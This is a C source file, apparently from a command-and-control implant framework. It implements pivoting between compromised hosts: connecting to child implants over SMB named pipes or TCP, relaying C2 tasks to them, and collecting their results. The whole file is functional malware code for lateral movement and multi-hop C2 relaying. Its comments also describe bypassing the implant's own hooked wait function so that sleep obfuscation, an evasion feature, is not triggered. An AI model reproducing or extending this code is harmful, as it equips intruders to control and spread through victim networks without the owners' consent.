/* beacon/src/Commands/Pivot.c
 * Parent-side pivot manager: link/unlink/pivot_exec + ProcessPivots.
 *
 * NAX_CMD_LINK      - connect to child (SMB pipe or TCP socket), read beat
 * NAX_CMD_UNLINK    - disconnect a linked child
 * NAX_CMD_PIVOT_EXEC- write data to child (tasks from C2)
 * NaxProcessPivots  - poll all pivot read events, collect child responses */

#include "Nax.h"
#include "Pivot.h"
#include "Transport.h"
#include "Pipe.h"

/* ========= [ TCP helpers for pivot socket I/O ] ========= */
/* Self-contained: only use Nax->Ws2.send/recv.  Included in every
 * transport build so any parent (HTTP/SMB/Blob/TCP) can link to
 * a TCP child. */

static BOOL PivotTcpSendAll( PNAX_INSTANCE Nax, UINT_PTR sock, const PBYTE data, UINT32 len ) {
    UINT32 sent = 0;
    while ( sent < len ) {
        INT n = Nax->Ws2.send( sock, (const char*)( data + sent ), (INT)( len - sent ), 0 );
        if ( n <= 0 ) return FALSE;
        sent += (UINT32)n;
    }
    return TRUE;
}

static BOOL PivotTcpRecvAll( PNAX_INSTANCE Nax, UINT_PTR sock, PBYTE buf, UINT32 len ) {
    UINT32 got = 0;
    while ( got < len ) {
        INT n = Nax->Ws2.recv( sock, (char*)( buf + got ), (INT)( len - got ), 0 );
        if ( n <= 0 ) return FALSE;
        got += (UINT32)n;
    }
    return TRUE;
}

static BOOL PivotTcpLpWrite( PNAX_INSTANCE Nax, UINT_PTR sock, const PBYTE data, UINT32 len ) {
    UINT32 hdr = len;
    if ( ! PivotTcpSendAll( Nax, sock, (PBYTE)&hdr, 4 ) ) return FALSE;
    if ( len == 0 ) return TRUE;
    return PivotTcpSendAll( Nax, sock, data, len );
}

static BOOL PivotTcpLpRead( PNAX_INSTANCE Nax, UINT_PTR sock, PBYTE buf, UINT32 buf_cap, UINT32* out_len ) {
    UINT32 hdr = 0;
    if ( ! PivotTcpRecvAll( Nax, sock, (PBYTE)&hdr, 4 ) ) return FALSE;
    if ( hdr == 0 || hdr > buf_cap ) return FALSE;
    if ( ! PivotTcpRecvAll( Nax, sock, buf, hdr ) ) return FALSE;
    *out_len = hdr;
    return TRUE;
}

/* ========= [ post async header read (SMB pivots only) ] ========= */

FUNC VOID NaxPostPivotHeaderRead( PNAX_INSTANCE Nax, NAX_PIVOT* p ) {
    if ( p->Async->RdPending )
        return;
    p->Async->RdHeader = 0;
    Nax->Kernel32.ResetEvent( p->Async->OvRead.hEvent );
    DWORD nRead = 0;
    BOOL ok = Nax->Kernel32.ReadFile( p->hPipe, &p->Async->RdHeader, 4, &nRead, &p->Async->OvRead );
    if ( ok ) {
        Nax->Kernel32.SetEvent( p->Async->OvRead.hEvent );
        p->Async->RdPending = TRUE;
    } else if ( Nax->Kernel32.GetLastError() == ERROR_IO_PENDING ) {
        p->Async->RdPending = TRUE;
    }
}

/* ========= [ CMD_LINK ] ========= */

FUNC INT NaxCmdLink( PNAX_INSTANCE Nax, UINT32 taskId, const PBYTE args, UINT32 args_len, PBYTE out, UINT32* out_len ) {
    if ( args_len < 6 )
        return NAX_ERR_INVAL;

    BYTE   linkType   = args[0];
    UINT32 nameLen    = *(UINT32*)( args + 1 );
    if ( 5 + nameLen > args_len || nameLen > 512 )
        return NAX_ERR_INVAL;

    CHAR target[520];
    MmZero( target, 520 );
    MmCopy( target, args + 5, nameLen );

    if ( linkType == NAX_PIV_LINK_TCP ) {
        /* ---- TCP pivot link: connect to child's TCP listen socket ---- */
        if ( ! NaxEnsureWs2( Nax ) )
            return NAX_ERR_NET;

        /* parse host:port or just port from target */
        UINT32 port = 0;
        UINT32 host_ip = 0;
        const CHAR* colon = NULL;
        for ( const CHAR* s = target; *s; s++ )
            if ( *s == ':' ) colon = s;

        if ( colon ) {
            /* host:port format */
            CHAR hostStr[260];
            UINT32 hostLen = (UINT32)( colon - target );
            if ( hostLen >= 260 ) return NAX_ERR_INVAL;
            MmCopy( hostStr, target, hostLen );
            hostStr[hostLen] = 0;
            host_ip = Nax->Ws2.inet_addr( hostStr );
            const CHAR* ps = colon + 1;
            while ( *ps >= '0' && *ps <= '9' ) { port = port * 10 + ( *ps - '0' ); ps++; }
        } else {
            /* just port — connect to localhost */
            const CHAR* ps = target;
            while ( *ps >= '0' && *ps <= '9' ) { port = port * 10 + ( *ps - '0' ); ps++; }
            host_ip = Nax->Ws2.inet_addr( "127.0.0.1" );
        }
        if ( port == 0 || port > 65535 )
            return NAX_ERR_INVAL;

        UINT_PTR sock = Nax->Ws2.socket( NAX_AF_INET, NAX_SOCK_STREAM, NAX_IPPROTO_TCP );
        if ( sock == (UINT_PTR)(~0) )
            return NAX_ERR_NET;

        struct sockaddr_in sa;
        MmZero( &sa, sizeof( sa ) );
        sa.sin_family      = NAX_AF_INET;
        sa.sin_port        = Nax->Ws2.htons( (UINT16)port );
        sa.sin_addr.s_addr = host_ip;

        if ( Nax->Ws2.connect( sock, (struct sockaddr*)&sa, sizeof( sa ) ) != 0 ) {
            Nax->Ws2.closesocket( sock );
            return NAX_ERR_NET;
        }

        /* recv timeout for blocking reads */
        UINT32 rcvTimeout = 10000;
        Nax->Ws2.setsockopt( sock, NAX_SOL_SOCKET, NAX_SO_RCVTIMEO,
                              (const char*)&rcvTimeout, sizeof( rcvTimeout ) );

        /* read LP-framed beat from child */
        PBYTE beatBuf = (PBYTE)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, 0x100000 );
        if ( ! beatBuf ) {
            Nax->Ws2.closesocket( sock );
            return NAX_ERR_NOMEM;
        }

        UINT32 beatLen = 0;
        if ( ! PivotTcpLpRead( Nax, sock, beatBuf, 0x100000, &beatLen ) || beatLen == 0 ) {
            Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, beatBuf );
            Nax->Ws2.closesocket( sock );
            return NAX_ERR_NET;
        }

        /* allocate pivot entry — no Async for TCP */
        NAX_PIVOT* pivot = (NAX_PIVOT*)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, sizeof( NAX_PIVOT ) );
        if ( ! pivot ) {
            Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, beatBuf );
            Nax->Ws2.closesocket( sock );
            return NAX_ERR_NOMEM;
        }
        MmZero( pivot, sizeof( NAX_PIVOT ) );
        pivot->Type  = NAX_PIV_T_TCP;
        pivot->Sock  = sock;
        pivot->hPipe = INVALID_HANDLE_VALUE;
        pivot->Async = NULL;
        pivot->Id    = taskId;

        /* Create WSA event for event-driven child socket monitoring.
         * The main loop adds SockEvent to the WFMO array so the agent
         * wakes only when this child has data f*/
        pivot->SockEvent = Nax->Ws2.WSACreateEvent();
        if ( pivot->SockEvent )
            Nax->Ws2.WSAEventSelect( sock, pivot->SockEvent, NAX_FD_READ | NAX_FD_CLOSE );

        pivot->Next  = Nax->PivotHead;
        Nax->PivotHead = pivot;

        /* result: linkType(1) | beatBuf */
        if ( beatLen < 4 ) {
            Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, beatBuf );
            return NAX_ERR_INVAL;
        }
        UINT32 resultLen = 1 + beatLen;
        if ( resultLen > *out_len ) {
            Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, beatBuf );
            return NAX_ERR_NOMEM;
        }
        out[0] = linkType;
        MmCopy( out + 1, beatBuf, beatLen );
        *out_len = resultLen;

        Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, beatBuf );
        return NAX_OK;

    } else {
        /* ---- SMB pipe link (original code) ---- */

        /* connect to child's pipe */
        HANDLE hPipe = Nax->Kernel32.CreateFileA( target, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_FLAG_OVERLAPPED, NULL );
        if ( hPipe == INVALID_HANDLE_VALUE ) {
            *(UINT32*)out = Nax->Kernel32.GetLastError();
            *out_len = 4;
            return NAX_ERR_NET;
        }

        /* set message mode */
        DWORD dwMode = PIPE_READMODE_MESSAGE;
        Nax->Kernel32.SetNamedPipeHandleState( hPipe, &dwMode, NULL, NULL );

        /* read beat from child: [4-byte len][beat data] */
        HANDLE hTempEvent = Nax->Kernel32.CreateEventA( NULL, TRUE, FALSE, NULL );
        if ( ! hTempEvent ) {
            Nax->Kernel32.CloseHandle( hPipe );
            return NAX_ERR_NOMEM;
        }

        UINT32 beatLen = 0;
        if ( ! NaxPipeRead( Nax, hPipe, hTempEvent, (PBYTE)&beatLen, 4 ) || beatLen == 0 || beatLen > 0x100000 ) {
            Nax->Ntdll.NtClose( hTempEvent );
            Nax->Kernel32.CloseHandle( hPipe );
            return NAX_ERR_NET;
        }

        PBYTE beatBuf = (PBYTE)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, beatLen );
        if ( ! beatBuf ) {
            Nax->Ntdll.NtClose( hTempEvent );
            Nax->Kernel32.CloseHandle( hPipe );
            return NAX_ERR_NOMEM;
        }

        if ( ! NaxPipeRead( Nax, hPipe, hTempEvent, beatBuf, beatLen ) ) {
            Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, beatBuf );
            Nax->Ntdll.NtClose( hTempEvent );
            Nax->Kernel32.CloseHandle( hPipe );
            return NAX_ERR_NET;
        }
        Nax->Ntdll.NtClose( hTempEvent );

        /* allocate async I/O state */
        NAX_PIVOT_ASYNC* async = (NAX_PIVOT_ASYNC*)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, sizeof( NAX_PIVOT_ASYNC ) );
        if ( ! async ) {
            Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, beatBuf );
            Nax->Kernel32.CloseHandle( hPipe );
            return NAX_ERR_NOMEM;
        }
        MmZero( async, sizeof( NAX_PIVOT_ASYNC ) );
        async->OvRead.hEvent = Nax->Kernel32.CreateEventA( NULL, TRUE, FALSE, NULL );
        async->hWriteEvent   = Nax->Kernel32.CreateEventA( NULL, TRUE, FALSE, NULL );

        /* allocate pivot entry */
        NAX_PIVOT* pivot = (NAX_PIVOT*)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, sizeof( NAX_PIVOT ) );
        if ( ! pivot ) {
            Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, async );
            Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, beatBuf );
            Nax->Kernel32.CloseHandle( hPipe );
            return NAX_ERR_NOMEM;
        }
        MmZero( pivot, sizeof( NAX_PIVOT ) );
        pivot->Type  = NAX_PIV_T_SMB;
        pivot->hPipe = hPipe;
        pivot->Async = async;
        pivot->Id    = taskId;
        pivot->Next  = Nax->PivotHead;
        Nax->PivotHead = pivot;

        /* arm the first async header read */
        NaxPostPivotHeaderRead( Nax, pivot );

        /* result: linkType(1) | watermark(4LE) | sessionId(16) | encrypted_data */
        if ( beatLen < 4 ) {
            Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, beatBuf );
            return NAX_ERR_INVAL;
        }
        UINT32 resultLen = 1 + beatLen;
        if ( resultLen > *out_len ) {
            Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, beatBuf );
            return NAX_ERR_NOMEM;
        }
        out[0] = linkType;
        MmCopy( out + 1, beatBuf, beatLen );
        *out_len = resultLen;

        Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, beatBuf );
        return NAX_OK;
    }
}

/* ========= [ CMD_UNLINK ] ========= */

FUNC INT NaxCmdUnlink( PNAX_INSTANCE Nax, const PBYTE args, UINT32 args_len, PBYTE out, UINT32* out_len ) {
    if ( args_len < 4 )
        return NAX_ERR_INVAL;

    UINT32 pivotId = *(UINT32*)args;
    BYTE   result  = 0;

    NAX_PIVOT** pp = &Nax->PivotHead;
    while ( *pp ) {
        NAX_PIVOT* p = *pp;
        if ( p->Id == pivotId ) {
            if ( p->Type == NAX_PIV_T_TCP ) {
                /* TCP pivot cleanup */
                Nax->Ws2.closesocket( p->Sock );
                *pp = p->Next;
                Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, p );
                result = 2; /* TCP type */
            } else {
                /* SMB pivot cleanup */
                if ( p->Async->RdPending )
                    Nax->Kernel32.CancelIo( p->hPipe );
                Nax->Kernel32.FlushFileBuffers( p->hPipe );
                Nax->Kernel32.DisconnectNamedPipe( p->hPipe );
                Nax->Kernel32.CloseHandle( p->hPipe );
                if ( p->Async->OvRead.hEvent )
                    Nax->Ntdll.NtClose( p->Async->OvRead.hEvent );
                if ( p->Async->hWriteEvent )
                    Nax->Ntdll.NtClose( p->Async->hWriteEvent );
                Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, p->Async );
                *pp = p->Next;
                Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, p );
                result = 1; /* SMB type */
            }
            break;
        }
        pp = &p->Next;
    }

    /* result: pivot_id(4LE) | pivot_type(1) */
    *(UINT32*)out = pivotId;
    out[4] = result;
    *out_len = 5;
    return NAX_OK;
}

/* ========= [ CMD_PIVOT_EXEC ] ========= */

FUNC INT NaxCmdPivotExec( PNAX_INSTANCE Nax, const PBYTE args, UINT32 args_len, PBYTE out, UINT32* out_len ) {
    if ( args_len < 8 )
        return NAX_ERR_INVAL;

    UINT32 pivotId  = *(UINT32*)( args );
    UINT32 dataLen  = *(UINT32*)( args + 4 );
    if ( 8 + dataLen > args_len )
        return NAX_ERR_INVAL;

    /* server sends empty pivot data when child has no tasks - skip the write
     * so we don't push a 0-length header that kills the child's pipe loop */
    if ( dataLen == 0 ) {
        *out_len = 0;
        return NAX_OK;
    }

    PBYTE data = (PBYTE)( args + 8 );

    NAX_PIVOT* p = Nax->PivotHead;
    while ( p ) {
        if ( p->Id == pivotId ) {
            if ( p->Type == NAX_PIV_T_TCP ) {
                PivotTcpLpWrite( Nax, p->Sock, data, dataLen );
            } else {
                NaxPipeWrite( Nax, p->hPipe, p->Async->hWriteEvent, data, dataLen );
                p->Async->DataSent = TRUE;
            }
            break;
        }
        p = p->Next;
    }

    *out_len = 0;
    return NAX_OK;
}

/* ========= [ ProcessPivots - collect child responses ] ========= */

/* Output format: concatenated entries, each: entry_len(4LE) | type(1) | body
 * type 0 = pivot data:  pivot_id(4) | data_len(4) | data
 * type 1 = auto-unlink: pivot_id(4) | disconnect_type(1)
 * Caller iterates entries and sends each as a separate result POST. */

FUNC UINT32 NaxProcessPivots( PNAX_INSTANCE Nax, PBYTE out, UINT32 out_cap ) {
    UINT32 written = 0;
    NAX_PIVOT** pp = &Nax->PivotHead;

    /* Bypass BeaconGate for pivot waits - the gated WaitForSingleObject
     * routes through sleep_mask which triggers sleep obfuscation when
     * timeout >= threshold.  Pivot waits are short synchronous polls for
     * child pipe data, not beacon sleep - they must never trigger it. */
    typedef DWORD (WINAPI *FN_WFSO)( HANDLE, DWORD );
    FN_WFSO realWfso = (FN_WFSO)Nax->Kernel32.WaitForSingleObject;
    for ( UINT32 i = 0; i < Nax->GateSwaps.Count; i++ ) {
        if ( Nax->GateSwaps.Entries[i].Slot == (PVOID*)&Nax->Kernel32.WaitForSingleObject ) {
            realWfso = (FN_WFSO)Nax->GateSwaps.Entries[i].Original;
            break;
        }
    }

    while ( *pp ) {
        NAX_PIVOT* p = *pp;
        BOOL broken = FALSE;

        /* ---- TCP pivot: poll with select() ---- */
        if ( p->Type == NAX_PIV_T_TCP ) {
            UINT32 msgCount = 0;
            while ( 1 ) {
                /* check socket readability with select() */
                fd_set rfds;
                FD_ZERO( &rfds );
                FD_SET( (SOCKET)p->Sock, &rfds );
                struct timeval tv;
                tv.tv_sec  = 0;
                tv.tv_usec = ( msgCount == 0 ) ? 100000 : 0; /* 100ms first poll, 0 after */

                INT sel = Nax->Ws2.select( 0, &rfds, NULL, NULL, &tv );
                if ( sel <= 0 ) break; /* timeout or error */

                /* data available — blocking LP read */
                UINT32 hdr = 0;
                if ( ! PivotTcpRecvAll( Nax, p->Sock, (PBYTE)&hdr, 4 ) ) { broken = TRUE; break; }
                if ( hdr == 0 || hdr > 0x1000000 ) { broken = TRUE; break; }

                PBYTE msgBuf = (PBYTE)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, hdr );
                if ( ! msgBuf ) { broken = TRUE; break; }
                if ( ! PivotTcpRecvAll( Nax, p->Sock, msgBuf, hdr ) ) {
                    Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, msgBuf );
                    broken = TRUE;
                    break;
                }
                msgCount++;
                NaxDbg( Nax, "[pivot-tcp] read msg #%u from pivot %08x (%u bytes)", msgCount, p->Id, hdr );

                /* entry: entry_len(4) | type(1)=DATA | pivot_id(4) | data_len(4) | data */
                UINT32 entryBody = 1 + 4 + 4 + hdr;
                if ( written + 4 + entryBody <= out_cap ) {
                    PBYTE cur = out + written;
                    *(UINT32*)cur = entryBody;
                    cur[4] = NAX_PIV_TYPE_DATA;
                    *(UINT32*)( cur + 5 ) = p->Id;
                    *(UINT32*)( cur + 9 ) = hdr;
                    MmCopy( cur + 13, msgBuf, hdr );
                    written += 4 + entryBody;
                }
                Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, msgBuf );
            }

            if ( broken ) {
                /* auto-unlink TCP pivot */
                if ( p->SockEvent ) {
                    Nax->Ws2.WSACloseEvent( p->SockEvent );
                    p->SockEvent = NULL;
                }
                Nax->Ws2.closesocket( p->Sock );

                UINT32 entryBody = 1 + 4 + 1;
                if ( written + 4 + entryBody <= out_cap ) {
                    PBYTE cur = out + written;
                    *(UINT32*)cur = entryBody;
                    cur[4] = NAX_PIV_TYPE_UNLINK;
                    *(UINT32*)( cur + 5 ) = p->Id;
                    cur[9] = 10; /* PIVOT_TYPE_DISCONNECT */
                    written += 4 + entryBody;
                }
                *pp = p->Next;
                Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, p );
            } else {
                pp = &p->Next;
            }
            continue;
        }

        /* ---- SMB pivot: async overlapped pipe I/O ---- */

        NaxPostPivotHeaderRead( Nax, p );
        if ( ! p->Async->RdPending ) {
            broken = TRUE;
            goto _cleanup;
        }

        /* Wait synchronously so child responses are collected in the
         * same relay cycle before the output goes out.  2 s covers slow
         * BOFs (whoami enumerating groups/privileges via LookupAccountSid)
         * and multi-hop SMB chains where the intermediary must wait for
         * grandchildren before relaying results to the parent. */
        DWORD  waitMs   = 0;
        UINT64 deadline = 0;
        if ( p->Async->DataSent ) {
            waitMs   = 2000;
            deadline = Nax->Kernel32.GetTickCount64() + 2000;
            NaxDbg( Nax, "[pivot] DataSent=1 for pivot %08x, waitMs=%u", p->Id, waitMs );
        }
        p->Async->DataSent = FALSE;

        /* collect available messages */
        UINT32 msgCount = 0;
        while ( 1 ) {
            DWORD w = realWfso( p->Async->OvRead.hEvent, waitMs );
            if ( w == WAIT_TIMEOUT ) {
                NaxDbg( Nax, "[pivot] wait timeout after %u msgs (waitMs=%u)", msgCount, waitMs );
                break;
            }
            if ( w != WAIT_OBJECT_0 ) { broken = TRUE; break; }

            DWORD nRead = 0;
            if ( ! Nax->Kernel32.GetOverlappedResult( p->hPipe, &p->Async->OvRead, &nRead, FALSE ) ) {
                if ( Nax->Kernel32.GetLastError() == ERROR_IO_INCOMPLETE )
                    break;
                broken = TRUE;
                break;
            }
            p->Async->RdPending = FALSE;
            UINT32 msgLen = p->Async->RdHeader;
            if ( msgLen == 0 || msgLen > 0x1000000 ) { broken = TRUE; break; }

            /* read message body */
            PBYTE msgBuf = (PBYTE)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, msgLen );
            if ( ! msgBuf ) { broken = TRUE; break; }

            HANDLE hEvt = p->Async->OvRead.hEvent;
            if ( ! NaxPipeRead( Nax, p->hPipe, hEvt, msgBuf, msgLen ) ) {
                Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, msgBuf );
                broken = TRUE;
                break;
            }
            msgCount++;
            NaxDbg( Nax, "[pivot] read msg #%u from pivot %08x (%u bytes)", msgCount, p->Id, msgLen );

            /* entry: entry_len(4) | type(1)=DATA | pivot_id(4) | data_len(4) | data */
            UINT32 entryBody = 1 + 4 + 4 + msgLen;
            if ( written + 4 + entryBody <= out_cap ) {
                PBYTE cur = out + written;
                *(UINT32*)cur = entryBody;
                cur[4] = NAX_PIV_TYPE_DATA;
                *(UINT32*)( cur + 5 ) = p->Id;
                *(UINT32*)( cur + 9 ) = msgLen;
                MmCopy( cur + 13, msgBuf, msgLen );
                written += 4 + entryBody;
            }
            Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, msgBuf );

            /* Recompute wait from remaining budget so stale heartbeats
             * in the pipe don't starve deeper relay chains. */
            if ( deadline ) {
                UINT64 now = Nax->Kernel32.GetTickCount64();
                waitMs = ( now >= deadline ) ? 0 : (DWORD)( deadline - now );
            }
            if ( waitMs > 100 )
                waitMs = 100;

            /* arm next header read */
            NaxPostPivotHeaderRead( Nax, p );
            if ( ! p->Async->RdPending ) break;
        }

    _cleanup:
        if ( broken ) {
            Nax->Kernel32.CancelIo( p->hPipe );
            Nax->Kernel32.CloseHandle( p->hPipe );
            if ( p->Async->OvRead.hEvent )
                Nax->Ntdll.NtClose( p->Async->OvRead.hEvent );
            if ( p->Async->hWriteEvent )
                Nax->Ntdll.NtClose( p->Async->hWriteEvent );
            Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, p->Async );

            /* entry: entry_len(4) | type(1)=UNLINK | pivot_id(4) | disconnect_type(1) */
            UINT32 entryBody = 1 + 4 + 1;
            if ( written + 4 + entryBody <= out_cap ) {
                PBYTE cur = out + written;
                *(UINT32*)cur = entryBody;
                cur[4] = NAX_PIV_TYPE_UNLINK;
                *(UINT32*)( cur + 5 ) = p->Id;
                cur[9] = 10; /* PIVOT_TYPE_DISCONNECT */
                written += 4 + entryBody;
            }

            *pp = p->Next;
            Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, p );
        } else {
            pp = &p->Next;
        }
    }
    return written;
}
